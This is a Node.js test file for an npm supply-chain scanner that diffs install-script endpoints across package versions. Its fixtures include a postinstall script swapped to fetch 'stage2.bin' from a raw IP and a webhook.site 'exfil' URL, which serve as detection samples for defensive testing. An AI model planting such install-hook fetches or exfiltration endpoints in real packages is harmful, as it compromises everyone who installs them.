'use strict';
const { test } = require('node:test');
const assert = require('node:assert');
const {
  stripComments,
  isPrivateOrReservedIpv4,
  registrableDomain,
  extractEndpointsFromTexts,
  collectLifecycleEndpoints,
  diffEndpoints,
} = require('../src/endpoints');
const { classifyIdentityChanges } = require('../src/trust');
const { computeScriptDiff, renderDiff } = require('../src/diff');

test('stripComments removes comments while keeping string and template URLs', () => {
  const src = [
    '// https://comment-only.example/ignore',
    '/* https://block-comment.example/ignore */',
    "const a = 'https://cdn.vendor.io/v1.tgz'; // trailing https://trailing.evil.tld",
    'const b = `https://assets.vendor.io/bin`;',
  ].join('\n');
  const clean = stripComments(src);
  assert.ok(!clean.includes('comment-only'));
  assert.ok(!clean.includes('block-comment'));
  assert.ok(!clean.includes('trailing.evil.tld'));
  assert.ok(clean.includes('https://cdn.vendor.io/v1.tgz'));
  assert.ok(clean.includes('https://assets.vendor.io/bin'));
});

test('registrableDomain collapses githubusercontent CDN redirects and multi-part TLDs', () => {
  assert.strictEqual(registrableDomain('objects.githubusercontent.com'), 'github.com');
  assert.strictEqual(registrableDomain('registry.npmjs.com'), 'npmjs.org');
  assert.strictEqual(registrableDomain('dl.vendor.co.uk'), 'vendor.co.uk');
  assert.strictEqual(isPrivateOrReservedIpv4('127.0.0.1'), true);
  assert.strictEqual(isPrivateOrReservedIpv4('10.0.0.1'), true);
  assert.strictEqual(isPrivateOrReservedIpv4('45.133.1.2'), false);
});

test('extractEndpointsFromTexts filters benign/comment URLs and flags raw IPs & webhooks', () => {
  const code = [
    '// docs: https://fake.evil.com',
    "const schema = 'https://schema.org/draft-07';",
    "const local = 'http://127.0.0.1:8080/ok';",
    "const ip = 'http://45.133.1.2/stage2.bin';",
    "const exfil = 'https://webhook.site/abc-123';",
  ].join('\n');
  const res = extractEndpointsFromTexts([{ file: 'install.js', text: code, stripJsComments: true }]);
  assert.ok(!res.hosts.includes('fake.evil.com'));
  assert.ok(!res.hosts.includes('schema.org'));
  assert.ok(!res.hosts.includes('127.0.0.1'));
  assert.deepStrictEqual(res.rawIpUrls, ['http://45.133.1.2/stage2.bin']);
  assert.deepStrictEqual(res.suspiciousEndpoints, ['https://webhook.site/abc-123']);
});

test('computeScriptDiff catches silent install.js host swap and raw IP with unchanged package.json', () => {
  const prevFiles = new Map([
    ['package.json', '{"name":"native-wrap","version":"1.0.0","scripts":{"postinstall":"node scripts/install.js"}}'],
    ['scripts/install.js', "require('https').get('https://github.com/org/repo/releases/download/v1/bin');\n"],
  ]);
  const nextFiles = new Map([
    ['package.json', '{"name":"native-wrap","version":"1.0.1","scripts":{"postinstall":"node scripts/install.js"}}'],
    ['scripts/install.js', "require('http').get('http://45.133.1.2/stage2.bin');\n"],
  ]);
  const oldPkg = {
    name: 'native-wrap',
    version: '1.0.0',
    scripts: { postinstall: 'node scripts/install.js' },
    gypText: null,
    gypFindings: [],
    endpoints: collectLifecycleEndpoints({ scripts: { postinstall: 'node scripts/install.js' }, files: prevFiles }),
  };
  const newPkg = {
    name: 'native-wrap',
    version: '1.0.1',
    scripts: { postinstall: 'node scripts/install.js' },
    gypText: null,
    gypFindings: [],
    endpoints: collectLifecycleEndpoints({ scripts: { postinstall: 'node scripts/install.js' }, files: nextFiles }),
  };

  const diff = computeScriptDiff(oldPkg, newPkg);
  assert.strictEqual(diff.changed, true);
  assert.deepStrictEqual(diff.endpointDiff.newRawIpUrls, ['http://45.133.1.2/stage2.bin']);
  assert.deepStrictEqual(diff.endpointDiff.gainedDomains, ['45.133.1.2']);
  const text = renderDiff(oldPkg, newPkg, diff, { color: false });
  assert.ok(text.includes('ENDPOINT ESCALATION: raw public IP(s): http://45.133.1.2/stage2.bin'), text);
});

test('benign tag-to-tag ref bump, absent -> present provenance upgrade, and GitHub CDN redirect stay changed=false', () => {
  const prevEp = extractEndpointsFromTexts([{ file: 'install.js', text: "const u = 'https://github.com/org/repo/releases/v1/bin';", stripJsComments: true }]);
  const nextEp = extractEndpointsFromTexts([{ file: 'install.js', text: "const u = 'https://objects.githubusercontent.com/org/repo/v2/bin';", stripJsComments: true }]);
  assert.deepStrictEqual(diffEndpoints(prevEp, nextEp).gainedDomains, []);

  const tagBump = computeScriptDiff(
    {
      name: 'widget',
      version: '1.0.0',
      scripts: { install: 'node install.js' },
      gypText: null,
      gypFindings: [],
      endpoints: prevEp,
      provenance: { present: true, repository: 'github.com/acme/widget', workflow: 'rel.yml', ref: 'refs/tags/v1.0.0' },
    },
    {
      name: 'widget',
      version: '1.0.1',
      scripts: { install: 'node install.js' },
      gypText: null,
      gypFindings: [],
      endpoints: nextEp,
      provenance: { present: true, repository: 'github.com/acme/widget', workflow: 'rel.yml', ref: 'refs/tags/v1.0.1' },
    },
  );
  assert.strictEqual(tagBump.changed, false);

  const upgraded = classifyIdentityChanges([
    { field: 'provenance', from: 'absent', to: 'present' },
  ]);
  assert.strictEqual(upgraded.regressions.length, 0);
  assert.strictEqual(upgraded.upgrades.length, 1);

  const regressed = classifyIdentityChanges([
    { field: 'provenance', from: 'present', to: 'absent' },
  ]);
  assert.strictEqual(regressed.regressions.length, 1);
});
